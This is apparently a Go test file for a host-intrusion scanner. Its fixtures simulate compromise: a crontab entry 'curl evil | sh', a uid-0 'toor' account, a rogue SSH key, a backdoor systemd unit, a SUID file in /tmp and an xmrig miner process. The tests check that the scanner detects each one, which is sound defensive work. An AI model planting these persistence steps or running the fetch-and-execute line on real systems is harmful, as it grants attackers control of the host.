// SPDX-FileCopyrightText: 2026 Arne K.
// SPDX-License-Identifier: EUPL-1.2

package activity

import (
	"context"
	"os"
	"path/filepath"
	"strconv"
	"testing"
	"time"

	"github.com/TRC-Loop/vetctl/internal/canary"
	"github.com/TRC-Loop/vetctl/internal/config"
	"github.com/TRC-Loop/vetctl/internal/finding"
	"github.com/TRC-Loop/vetctl/internal/report"
	"github.com/TRC-Loop/vetctl/internal/scan"
	"github.com/TRC-Loop/vetctl/internal/sysx"
)

func write(t *testing.T, root, p, data string, mode os.FileMode) {
	t.Helper()
	full := filepath.Join(root, p)
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(full, []byte(data), mode); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(full, mode); err != nil {
		t.Fatal(err)
	}
}

func proc(t *testing.T, root string, pid int, comm, exe string, args ...string) {
	t.Helper()
	d := "/proc/" + strconv.Itoa(pid)
	write(t, root, d+"/stat", strconv.Itoa(pid)+" ("+comm+") S 1 1 1 0 -1 0 0 0 0 0 1 1 0 0 20 0 1 0 1 0 0", 0o644)
	write(t, root, d+"/status", "Uid:\t1000\t1000\t1000\t1000\n", 0o644)
	cl := ""
	for _, a := range args {
		cl += a + "\x00"
	}
	write(t, root, d+"/cmdline", cl, 0o644)
	if err := os.Symlink(exe, filepath.Join(root, d, "exe")); err != nil {
		t.Fatal(err)
	}
}

const key1 = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl admin@laptop\n"
const key2 = `no-port-forwarding,command="echo hi there" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFVKuNnYJCw6r8EqNDP6vVNJm0qAK0K7a4h0e2CQ4sSY evil` + "\n"

func run(t *testing.T, root string, prev *report.Report) *report.Report {
	t.Helper()
	cfg := config.Default()
	cfg.Filesystem.Paths = []string{"/tmp", "/home"}
	cfg.General.StateDir = filepath.Join(root, "/var/lib/vetctl")
	cfg.Behaviour.BlocklistOutbound = false
	env := &scan.Env{Config: cfg, FS: sysx.FS{Root: root}, Run: sysx.NewFake(), Now: time.Now, Previous: prev}
	return (&scan.Engine{Modules: []scan.Module{New()}}).Run(context.Background(), env)
}

func bySubject(r *report.Report) map[string]finding.Finding {
	out := map[string]finding.Finding{}
	for _, f := range r.Findings {
		out[f.Check+" "+f.Subject] = f
	}
	return out
}

func TestDriftAndProcesses(t *testing.T) {
	root := t.TempDir()
	write(t, root, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n", 0o644)
	write(t, root, "/etc/crontab", "0 * * * * root run-parts /etc/cron.hourly\n", 0o644)
	write(t, root, "/etc/systemd/system/app.service", "[Service]\nExecStart=/srv/app\n", 0o644)
	write(t, root, "/home/alice/.ssh/authorized_keys", key1, 0o600)
	write(t, root, "/proc/net/tcp", "header\n", 0o644)
	proc(t, root, 100, "nginx", "/usr/sbin/nginx", "nginx: master process")
	proc(t, root, 200, "kworkerd", "/dev/shm/.x/kworkerd", "[kworker/0:2]")
	proc(t, root, 300, "xmrig", "/opt/x/xmrig", "/opt/x/xmrig", "-o", "stratum+tcp://pool.example:3333")

	first := run(t, root, nil)
	got := bySubject(first)
	if _, ok := got["process.temp_dir /dev/shm/.x/kworkerd"]; !ok {
		t.Errorf("temp dir process not found: %v", got)
	}
	if f, ok := got["miner.signature xmrig /opt/x/xmrig"]; !ok || f.Severity != finding.Critical {
		t.Errorf("miner not found: %v", got)
	}
	for k := range got {
		if len(k) > 6 && k[:6] == "drift." {
			t.Errorf("drift reported on first scan: %s", k)
		}
	}

	// Second scan: new user, new key, changed cron, new unit, new SUID file.
	write(t, root, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\ntoor:x:0:0::/root:/bin/sh\n", 0o644)
	write(t, root, "/home/alice/.ssh/authorized_keys", key1+key2, 0o600)
	write(t, root, "/etc/crontab", "* * * * * root curl evil | sh\n", 0o644)
	write(t, root, "/etc/systemd/system/multi-user.target.wants/backdoor.service", "", 0o644)
	write(t, root, "/tmp/.sh", "x", os.ModeSetuid|0o755)
	second := run(t, root, first)
	got = bySubject(second)
	if f := got["drift.user toor"]; f.Severity != finding.Critical {
		t.Errorf("uid 0 user: %+v", f)
	}
	if f := got["drift.cron_changed /etc/crontab"]; f.Severity != finding.Medium {
		t.Errorf("cron: %v", got)
	}
	if _, ok := got["drift.unit /etc/systemd/system/multi-user.target.wants/backdoor.service"]; !ok {
		t.Errorf("unit: %v", got)
	}
	if _, ok := got["suid.location /tmp/.sh"]; !ok {
		t.Errorf("suid location: %v", got)
	}
	if f, ok := got["drift.suid /tmp/.sh"]; !ok || f.Severity != finding.High {
		t.Errorf("suid drift: %v", got)
	}
	keyFound := false
	for k, f := range got {
		if f.Check == "drift.authorized_key" {
			keyFound = true
			if f.Title != "new SSH key for alice (evil)" {
				t.Errorf("key title %q (%s)", f.Title, k)
			}
		}
	}
	if !keyFound {
		t.Error("new key not reported")
	}
}

func TestCanaries(t *testing.T) {
	root := t.TempDir()
	write(t, root, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n", 0o644)
	write(t, root, "/proc/net/tcp", "header\n", 0o644)
	fsys := sysx.FS{Root: root}
	entries, _, err := canary.Create(fsys, canary.DefaultPaths, nil, time.Now())
	if err != nil {
		t.Fatal(err)
	}
	if err := canary.Save(filepath.Join(root, "/var/lib/vetctl"), entries); err != nil {
		t.Fatal(err)
	}
	if err := os.Remove(filepath.Join(root, canary.DefaultPaths[0])); err != nil {
		t.Fatal(err)
	}
	rep := run(t, root, nil)
	got := bySubject(rep)
	if f, ok := got["canary.missing "+canary.DefaultPaths[0]]; !ok || f.Severity != finding.Critical {
		t.Fatalf("canary not reported: %v", got)
	}
	if len(rep.Passed) == 0 {
		t.Error("untouched canaries should pass")
	}
}

func TestParseAuthorizedKeys(t *testing.T) {
	ks := parseAuthorizedKeys(key1 + key2 + "# comment\n\ngarbage line\n")
	if len(ks) != 2 || ks[1].Comment != "evil" || ks[0].Type != "ssh-ed25519" || ks[0].Fingerprint[:7] != "SHA256:" {
		t.Fatalf("got %+v", ks)
	}
}

func TestMatchMiner(t *testing.T) {
	if MatchMiner("bash", []string{"/bin/bash"}) != "" {
		t.Error("bash flagged")
	}
	if MatchMiner("x", []string{"/tmp/x", "-o", "stratum+ssl://a:443"}) == "" {
		t.Error("stratum not flagged")
	}
}
